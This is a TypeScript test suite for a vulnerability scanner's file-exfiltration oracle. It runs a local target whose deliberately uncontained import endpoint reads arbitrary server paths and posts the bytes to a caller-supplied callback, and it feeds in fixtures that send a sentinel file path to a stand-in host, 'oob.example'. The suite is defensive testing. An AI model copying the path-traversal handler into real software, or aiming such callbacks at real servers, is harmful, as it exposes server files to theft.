/**
 * Audit 12 unlock 2 (`egress_exfil` `fs_sentinel_egress`): the round's host-planted out-of-root file sentinel reaching
 * the probe's own OOB canary callback. Rung-1 loopback (< 5s) over a REAL canary broker and the real prove host: a
 * 127.0.0.1 target's import feature reads a server path and posts its bytes to the request's `notify` URL with the lab
 * egress sink's host-HMAC'd preamble; the broker attests the sentinel echo by digest only; the untouched kernel
 * `assessSentinelEgress` settles every round:
 *   - an uncontained import (probe names the sentinel's path) confirms in both rounds, digest only;
 *   - clean twins never confirm (0 FP): a root-contained import, a callback without the attested preamble, and a target
 *     that also returns the file in-band (the sentinel on a recorded plane);
 * plus pure kernel negative controls over the shared causal core (cut scan, control echo, pre-probe echo, plant after
 * the control, unfired control, unattested echo).
 */
import assert from 'node:assert/strict'
import { createHash, randomBytes } from 'node:crypto'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { after, before, describe, it } from 'node:test'
import { labEgressPreambleHeaderLine } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import { liveHostRuntime } from '../src/server/core/fx/host-runtime.ts'
import type {
  HostWireAuthCustody,
  WireBindingHmac,
} from '../src/server/core/ports/kernel-host-ports.ts'
import type { RuntimeHttpRequest } from '../src/server/core/ports/kovo-scan-runtime.ts'
import type { HostFactLog } from '../src/server/host-fact-log.ts'
import {
  assessSentinelEgress,
  type EgressExchange,
  type SentinelEgressInput,
} from '../src/server/kernel/oracles/egress-exfil.ts'
import '../src/server/storage/oob-relay.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import { OOB_DIRECT_TARGET } from '../src/server/verify/coding-prove/oob/custody-snapshot.ts'
import type { CodingProveHostOptions } from '../src/server/verify/coding-prove/prove-host.ts'
import {
  bindRecordedEvidence,
  createProveHostFactLog,
  createProveHostKernel,
  NO_ROLE_DENIAL_WITNESSES,
} from '../src/server/verify/coding-prove/prove-host-ports.ts'
import { bindBrokerOobCustody } from '../src/server/verify/coding-prove/oob/carrier-mint.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import { NO_REDEEMED_TOKEN_BROKER } from '../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import {
  NO_SESSION_JARS,
  attestedPersonas,
  proveHostTestPorts,
} from './helpers/prove-host-test-ports.ts'
import { TEST_SOURCE_REPO } from './helpers/source-repo.ts'

type TargetMode = 'uncontained' | 'contained' | 'no_preamble' | 'in_band_too' | 'in_band_cut'

const PERSONAS = [
  { id: 'alice', tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
] as const
const sha256 = (v: string): string => createHash('sha256').update(v).digest('hex')

let broker: CanaryBroker
let target: Server
let targetOrigin = ''
let mode: TargetMode = 'uncontained'
let runId = ''
const webRoot = mkdtempSync(join(tmpdir(), 'kovo-a12-webroot-'))
writeFileSync(join(webRoot, 'notes.txt'), 'public notes')

/** One strictly increasing host clock for send spans, broker receipts and the watch close. */
let lastHostMs = 0
const hostNow = (): number => (lastHostMs = Math.max(Date.now(), lastHostMs + 1))

/** The import feature: reads `source` (resolved against the served root) and posts its bytes to `notify`. */
function importBytes(source: string): string | null {
  const at = resolve(webRoot, source)
  if (mode === 'contained' && !at.startsWith(`${webRoot}/`)) return null
  try {
    return readFileSync(at, 'utf8')
  } catch {
    return null
  }
}

before(async () => {
  broker = new CanaryBroker({ now: hostNow })
  await broker.startListener({ host: '127.0.0.1', port: 0 })
  target = createServer((req, res) => {
    let raw = ''
    req.on('data', c => (raw += c))
    req.on('end', () => {
      void (async () => {
        res.setHeader('content-type', 'application/json')
        if (req.url !== '/api/import') return void res.end('{"ok":true}')
        const body = JSON.parse(raw || '{}') as Record<string, string>
        const bytes = importBytes(String(body['source']))
        const [name = '', value = ''] = labEgressPreambleHeaderLine({
          runId,
          containerId: 'c1',
          connId: 'k1',
        })
          .trim()
          .split(': ')
        const hit = await fetch(String(body['notify']), {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
            ...(mode === 'no_preamble' ? {} : { [name]: value }),
          },
          body: JSON.stringify({ imported: bytes }),
          signal: AbortSignal.timeout(2_000),
        })
        await hit.text()
        res.end(
          JSON.stringify(
            mode === 'in_band_too' || mode === 'in_band_cut' ? { imported: bytes } : { ok: true },
          ),
        )
      })().catch((err: unknown) => {
        res.statusCode = 500
        res.end(String(err))
      })
    })
  })
  await new Promise<void>(done => target.listen(0, '127.0.0.1', done))
  targetOrigin = `http://127.0.0.1:${(target.address() as AddressInfo).port}`
})

after(async () => {
  target.closeAllConnections()
  await new Promise<void>(done => target.close(() => done()))
  await broker.stopListener()
  broker.closeOob()
  rmSync(webRoot, { recursive: true, force: true })
})

/** The broker's persona-vault custody of a hop sent as `persona` (its bearer atom, persona-bound). */
const vaultCustodyOf = (persona: string): HostWireAuthCustody => {
  const atom = sha256(`atom:${persona}`) as WireBindingHmac
  return {
    wireCredentialAtoms: [{ carrier: 'header', name: 'authorization', valueHmac: atom }],
    setCookieTransitions: [],
    livenessAblatedAtomHmac: null,
    hostPersonaBinding: { kind: 'persona', personaHandle: persona, atomHmacs: [atom] },
  }
}

/** The same hop with no persona-vault atom on its wire (a caller-minted credential). */
const unboundCustodyOf = (persona: string): HostWireAuthCustody => ({
  ...vaultCustodyOf(persona),
  hostPersonaBinding: { kind: 'unbound' },
})

/** Loopback send recording every hop (persona bearer credential, host start / duration) into `factLog`. */
function loopbackSend(
  factLog: HostFactLog,
  custodyOf: (persona: string) => HostWireAuthCustody,
): CodingProveHostOptions['send'] {
  let seq = 0
  return async (persona: string, req: RuntimeHttpRequest, signal: AbortSignal) => {
    const url = new URL(req.url)
    const headers = { ...(req.headers ?? {}), authorization: `Bearer token-${persona}` }
    const startedAt = hostNow()
    const res = await fetch(url, {
      method: req.method,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
      signal,
    })
    const sent = await res.text()
    // `in_band_cut`: the file came back in-band, but the broker kept none of the reply body.
    const bodyTruncated = mode === 'in_band_cut'
    const body = bodyTruncated ? '' : sent
    const respHeaders = Object.fromEntries(res.headers.entries())
    const exchangeId = `${runId}:x${++seq}`
    const brokerReq = {
      origin: url.origin,
      method: req.method.toUpperCase(),
      pathAndQuery: `${url.pathname}${url.search}`,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
    }
    factLog.recordBrokerExchange(
      exchangeId,
      brokerReq as never,
      {
        ...brokerReq,
        status: res.status,
        reqHeaders: headers,
        respHeaders,
        body,
        bodyPreview: body,
        bodyTruncated,
        durationMs: hostNow() - startedAt,
      } as never,
      { actorTenant: 't-a', startedAt, wireAuthCustody: custodyOf(persona) },
    )
    return {
      status: res.status,
      headers: { ...respHeaders, 'x-kovo-exchange-id': exchangeId },
      body,
    }
  }
}

// The warm-up hop keeps the plant's host ms strictly before the control's send on a sub-ms loopback.
const SCRIPT = `const s = kovo.mint('fsSentinel', { webRoot: ${JSON.stringify(webRoot)} })
await kovo.user('alice').fetch('/api/ping')
const imp = source => kovo.user('alice').fetch('/api/import', { method: 'POST', json: { source, notify: kovo.mint('oobCanary') } })
await kovo.control(() => imp('notes.txt'))
await kovo.probe(() => imp(s.path))`

async function proveSentinelEgress(
  id: string,
  targetMode: TargetMode,
  custodyOf: (persona: string) => HostWireAuthCustody = vaultCustodyOf,
) {
  mode = targetMode
  runId = id
  const counters: string[] = []
  const factLog = createProveHostFactLog()
  const recording = bindRecordedEvidence(factLog, loopbackSend(factLog, custodyOf))
  const ports = proveHostTestPorts()
  const host = createCodingProveHost({
    runHorizon: { kind: 'unbounded', reason: 'test_round_timeout_only' },
    accountStanding: { kind: 'incomplete', why: 'no_set_up_record' },
    ...{ runId, targetOrigin, personas: attestedPersonas([...PERSONAS]) },
    runtime: liveHostRuntime,
    ...{ send: recording.send, evidence: recording.evidence, kernel: createProveHostKernel() },
    ...{ endSession: NO_SESSION_JARS, getRoleDenialWitnesses: NO_ROLE_DENIAL_WITNESSES },
    forkRoleWitnesses: { kind: 'unavailable', reason: 'test_no_role_denial_ledger' },
    sessionEndingRounds: { kind: 'unavailable', reason: 'test_no_run_broker' },
    redeemedTokens: NO_REDEEMED_TOKEN_BROKER,
    oobCustody: bindBrokerOobCustody(broker, runId, targetOrigin, OOB_DIRECT_TARGET, hostNow),
    sourceRepo: TEST_SOURCE_REPO,
    declaredRoutes: { kind: 'unavailable', reason: 'test_no_declared_routes' },
    kernelSnapshots: { kind: 'unavailable', reason: 'test_no_kis_store' },
    browserPort: { kind: 'unavailable', reason: 'test_no_rendered_browser' },
    sendWebsocket: { kind: 'unavailable', reason: 'test_no_websocket_transport' },
    ...{
      originQuiesce: ports.originQuiesce,
      fsSentinels: ports.fsSentinels,
      credentialVault: ports.credentialVault,
      targetLogs: ports.targetLogs,
      dbSnapshots: ports.dbSnapshots,
      planeCaptures: ports.planeCaptures,
      statementJournal: { kind: 'unavailable', reason: 'test_no_lab_db' },
      forkUniverse: ports.forkUniverse,
    },
    onCounter: (name: string) => counters.push(name),
  })
  using _narrowed = PROVE_OOB_DRAIN_WINDOW.narrowForTests(400)
  const outcome = await host.runProofScript({
    oracle: 'egress_exfil',
    mode: 'fs_sentinel_egress',
    script: SCRIPT,
  })
  return { outcome, counters }
}

describe('egress_exfil fs_sentinel_egress: host sentinel echo on the probe callback -> assessSentinelEgress', () => {
  it('arms the broker bound to no persona share one unattested sender: vulnerable confirms, contained twin rejects', async () => {
    const vuln = await proveSentinelEgress('a12-unbound-vuln', 'uncontained', unboundCustodyOf)
    assert.equal(vuln.outcome.confirmed, true, JSON.stringify(vuln.outcome))
    const clean = await proveSentinelEgress('a12-unbound-clean', 'contained', unboundCustodyOf)
    assert.equal(clean.outcome.confirmed, false, JSON.stringify(clean.outcome))
  })

  it('an uncontained import that posts the out-of-root sentinel confirms in both rounds, digest only', async () => {
    const { outcome, counters } = await proveSentinelEgress('a12-sentinel-vuln', 'uncontained')
    assert.equal(outcome.confirmed, true, JSON.stringify(outcome))
    const receipt = outcome.receipt as Record<string, Record<string, unknown>>
    for (const round of [receipt['round1'], receipt['round2']]) {
      assert.equal(round?.['mode'], 'fs_sentinel_egress')
      assert.equal(round?.['vulnClass'], 'path_traversal')
      assert.match(String(round?.['sentinelSha256']), /^[0-9a-f]{64}$/)
    }
    const confirmed = counters.filter(c => c === 'coding_prove.egress_exfil.fs_sentinel.confirmed')
    assert.equal(confirmed.length, 2)
  })

  for (const [twin, targetMode, code] of [
    ['a root-contained import', 'contained', 'egress_exfil_no_victim_echo'],
    [
      'a callback without the attested egress preamble',
      'no_preamble',
      'egress_exfil_no_victim_echo',
    ],
    ['a target that also returns the file in-band', 'in_band_too', 'egress_exfil_secret_public'],
    ['an in-band file whose reply the broker cut', 'in_band_cut', 'egress_exfil_reply_cut'],
  ] as const) {
    it(`${twin} never confirms (0 FP)`, async () => {
      const { outcome, counters } = await proveSentinelEgress(
        `a12-sentinel-${targetMode}`,
        targetMode,
      )
      assert.equal(outcome.confirmed, false)
      assert.equal(outcome.reasonCode, code, JSON.stringify(outcome))
      assert.ok(!counters.includes('coding_prove.egress_exfil.fs_sentinel.confirmed'))
    })
  }
})

const hex = (): string => randomBytes(32).toString('hex')
const ORIGIN = 'http://127.0.0.1:9'

/** One pure kernel round: a silent same-operation control, then the probe whose callback echoes the sentinel. */
function round(): SentinelEgressInput {
  const [plaintext, probeToken, controlToken] = [hex(), hex(), hex()]
  const ex = (
    exchangeId: string,
    startedAt: number,
    source: string,
    token: string,
  ): EgressExchange => {
    const body = JSON.stringify({ source, notify: `https://oob.example/${token}` })
    const requestHeaders = { 'content-type': 'application/json' }
    return {
      ...{ exchangeId, actorId: 'alice', startedAt, endedAt: startedAt + 5 },
      request: {
        origin: ORIGIN,
        method: 'POST',
        pathAndQuery: '/api/import',
        requestHeaders,
        requestBody: body,
      },
      wire: `POST /api/import HTTP/1.1\r\ncontent-type: application/json\r\n\r\n${body}`,
      reply: 'HTTP/1.1 200\r\ncontent-type: application/json\r\n\r\n{"ok":true}',
    }
  }
  const hit = (token: string, receivedAtMs: number, echoed: boolean) => ({
    ...{ token, tokenRunId: 'r1', hmacVerified: true, receivedAtMs, echoScan: 'whole' as const },
    echoes: echoed ? [{ secretKind: 'fs_sentinel', secretSha256: sha256(plaintext) }] : [],
  })
  return {
    ...{ runId: 'r1', actorId: 'alice', sentinel: { plaintext, plantedAtMs: 100 } },
    transcript: [
      ex('c', 200, 'notes.txt', controlToken),
      ex('p', 300, '/srv/kovo-fs-a/secret-b', probeToken),
    ],
    probe: { exchangeId: 'p', token: probeToken },
    control: { exchangeId: 'c', token: controlToken },
    hits: [hit(controlToken, 203, false), hit(probeToken, 303, true)],
    observedUntilMs: 400,
  }
}

describe('assessSentinelEgress: pure negative controls over the shared causal core', () => {
  it('the baseline round confirms', () => {
    const v = assessSentinelEgress(round())
    assert.equal(v.confirmed, true, JSON.stringify(v))
  })

  const cases: readonly (readonly [
    string,
    (r: SentinelEgressInput) => SentinelEgressInput,
    string,
  ])[] = [
    [
      'a cut echo scan on the control callback',
      r => ({ ...r, hits: [{ ...r.hits[0]!, echoScan: 'cut' }, r.hits[1]!] }),
      'egress_exfil_control_echo',
    ],
    [
      'the sentinel also echoed on the control token (by-design export of the file)',
      r => ({ ...r, hits: [{ ...r.hits[0]!, echoes: r.hits[1]!.echoes }, r.hits[1]!] }),
      'egress_exfil_control_echo',
    ],
    [
      'a sentinel echo before the probe was sent',
      r => ({ ...r, hits: [r.hits[0]!, { ...r.hits[1]!, receivedAtMs: 299 }] }),
      'egress_exfil_out_of_order',
    ],
    [
      'the sentinel planted after the control was sent',
      r => ({ ...r, sentinel: { ...r.sentinel, plantedAtMs: 250 } }),
      'egress_exfil_victim_secret_unseeded',
    ],
    ['an unfired control', r => ({ ...r, hits: [r.hits[1]!] }), 'egress_exfil_control_unfired'],
    [
      'an unattested probe echo',
      r => ({ ...r, hits: [r.hits[0]!, { ...r.hits[1]!, hmacVerified: false }] }),
      'egress_exfil_no_victim_echo',
    ],
    [
      'the sentinel on a recorded request plane',
      r => {
        const body = JSON.stringify({ note: r.sentinel.plaintext })
        const seed: EgressExchange = {
          ...{ exchangeId: 's', actorId: 'bob', startedAt: 150, endedAt: 151 },
          request: {
            origin: ORIGIN,
            method: 'POST',
            pathAndQuery: '/api/notes',
            requestBody: body,
          },
          wire: `POST /api/notes HTTP/1.1\r\ncontent-type: application/json\r\n\r\n${body}`,
          reply: 'HTTP/1.1 200\r\n\r\n{"ok":true}',
        }
        return { ...r, transcript: [seed, ...r.transcript] }
      },
      'egress_exfil_secret_public',
    ],
    [
      'a sentinel that is not an opaque host value',
      r => ({ ...r, sentinel: { ...r.sentinel, plaintext: 'short' } }),
      'egress_exfil_malformed_input',
    ],
  ]
  for (const [name, mutate, code] of cases) {
    it(`${name} rejects (0 FP)`, () => {
      const v = assessSentinelEgress(mutate(round()))
      assert.equal(v.confirmed, false, name)
      assert.equal(v.confirmed === false && v.code, code, JSON.stringify(v))
    })
  }
})
